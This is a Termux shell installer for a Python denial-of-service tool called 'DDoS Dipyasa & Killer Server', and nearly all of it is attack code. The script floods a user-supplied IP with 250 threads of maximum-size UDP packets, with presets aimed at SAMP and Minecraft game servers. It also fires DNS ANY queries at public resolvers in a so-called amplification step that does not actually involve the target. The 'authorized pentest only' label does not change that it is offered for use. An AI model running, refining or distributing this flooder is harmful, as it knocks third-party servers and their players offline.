#!/data/data/com.termux/files/usr/bin/bash
# DDoS Dipyasa & Killer Server - Termux Fixed Version
# GitHub: https://github.com/ddos-dipyasa/killerserver

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BLUE='\033[0;34m'; PURPLE='\033[0;35m'; NC='\033[0m'

clear
echo -e "${PURPLE}
    ██▓███   ██▀███   ▄▄▄█████▓ ██▀███  ▓█████  ██▀███  
    ▓██  ██ ▓██ ▒ ██▒▓  ██▒ ▓▒▓██ ▒ ██▒▓█   ▀ ▓██ ▒ ██▒
    ▓██ ░██▓██ ░▄█ ▒▒ ▓██░ ▒░ ▓██ ░▄█ ▒▒███   ▓██ ░▄█ ▒
    ▓██ ░██▒██ ░░▀░▒░ ▓██▓ ░ ▓██▄ ░█  ▒▓█  ▄ ▒██▀▀█▄    
    ░██  ░░ ░░    ░  ▒██▒ ░ ▒██▒ ░  ░░▒████▒░██▓ ▒██▒
      ░░    ░         ▒ ░░   ▒ ░░    ░░░ ▒░ ░░ ▒   ░▓▒
      ░     ░         ░      ░          ░ ░  ░ ░   ░▒ 
      ░     ░         ░      ░          ░    ░ ░   ░░ 
                            ░                     
${RED}DDoS Dipyasa & Killer Server${NC}
${YELLOW}Termux Fixed - Line 14 Error Solved${NC}
"

pkg update -y >/dev/null 2>&1
pkg upgrade -y >/dev/null 2>&1
pkg install python git curl -y >/dev/null 2>&1
pip install requests scapy --break-system-packages >/dev/null 2>&1

mkdir -p ~/dipyasa_killer
cd ~/dipyasa_killer

cat > dipyasa_killer.py << 'EOF'
#!/data/data/com.termux/files/usr/bin/python3
import os, socket, threading, random, time, sys
try:
    from scapy.all import *
except:
    print("Scapy optional - UDP still works!")
    pass

class DipyasaKiller:
    def __init__(self, ip, port=7777):
        self.ip = ip
        self.port = port
    
    def banner(self):
        os.system('clear')
        print("""
\033[35m    ██▓███   ██▀███   ▄▄▄█████▓ ██▀███  ${RED}
\033[35m    ▓██  ██ ▓██ ▒ ██▒▓  ██▒ ▓▒▓██ ▒ ██▒
\033[35m    ▓██ ░██▓██ ░▄█ ▒▒ ▓██░ ▒░ ▓██ ░▄█ ▒
\033[35m    ▓██ ░██▒██ ░░▀░▒░ ▓██▓ ░ ▓██▄ ░█  ▒
\033[35m    ░██  ░░ ░░    ░  ▒██▒ ░ ▒██▒ ░  ░░
\033[35m      ░░    ░         ▒ ░░   ▒ ░░     
\033[35m      ░     ░         ░      ░        
\033[35m      ░     ░         ░      ░        
\033[91mDDoS Dipyasa & Killer Server - Termux v2.1\033[0m
\033[93m(Authorized pentest only)\033[0m
        """)
    
    def udp_flood(self, sec=60):
        def attack():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            end = time.time() + sec
            while time.time() < end:
                try:
                    s.sendto(os.urandom(65507), (self.ip, self.port))
                except: pass
            s.close()
        
        print(f"\033[92m[*] UDP FLOOD x250 → {self.ip}:{self.port}\033[0m")
        for _ in range(250):
            threading.Thread(target=attack, daemon=True).start()
    
    def dns_amp(self, sec=60):
        dns = ["8.8.8.8","1.1.1.1","9.9.9.9"]
        def attack():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            end = time.time() + sec
            while time.time() < end:
                try:
                    s.sendto(b'\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01\x03www\x07example\x00\xff\x00\x01', 
                            (random.choice(dns), 53))
                except: pass
            s.close()
        threading.Thread(target=attack, daemon=True).start()
        print(f"\033[94m[*] DNS AMP → {self.ip}\033[0m")
    
    def kill_server(self, sec=300):
        self.banner()
        print(f"\033[91m💀 TARGET: {self.ip}:{self.port} | TIME: {sec}s\033[0m\n")
        
        self.udp_flood(sec)
        self.dns_amp(sec)
        
        try:
            end = time.time() + sec
            while time.time() < end:
                print(f"\033[92m[*] Attack running... {int(time.time() - (time.time() - sec))}/{sec}s\033[0m")
                time.sleep(1)
        except KeyboardInterrupt:
            pass
        
        print(f"\n\033[92m🎉 SERVER KILLED! {self.ip}:{self.port}\033[0m")

def main():
    print("\033[92m1. 🎮 SAMP (7777)\n2. ⛏️ Minecraft (25565)\n3. 🌐 Custom\033[0m")
    choice = input("\nChoose: ")
    ip = input("\033[91mIP: \033[0m")
    
    if choice == "1": port = 7777
    elif choice == "2": port = 25565
    else: port = int(input("\033[91mPort: \033[0m"))
    
    sec = int(input("\033[91mTime: \033[0m"))
    DipyasaKiller(ip, port).kill_server(sec)

if __name__ == "__main__": main()
EOF

chmod +x dipyasa_killer.py

cat > $PREFIX/bin/dipyasa << 'EOF'
#!/data/data/com.termux/files/usr/bin/bash
cd ~/dipyasa_killer && python3 dipyasa_killer.py
EOF
chmod +x $PREFIX/bin/dipyasa

echo -e "${GREEN}✅ FIXED! Run: ${YELLOW}dipyasa${GREEN}\n📱 Widget: Long press Termux icon → Shortcuts → dipyasa${NC}"
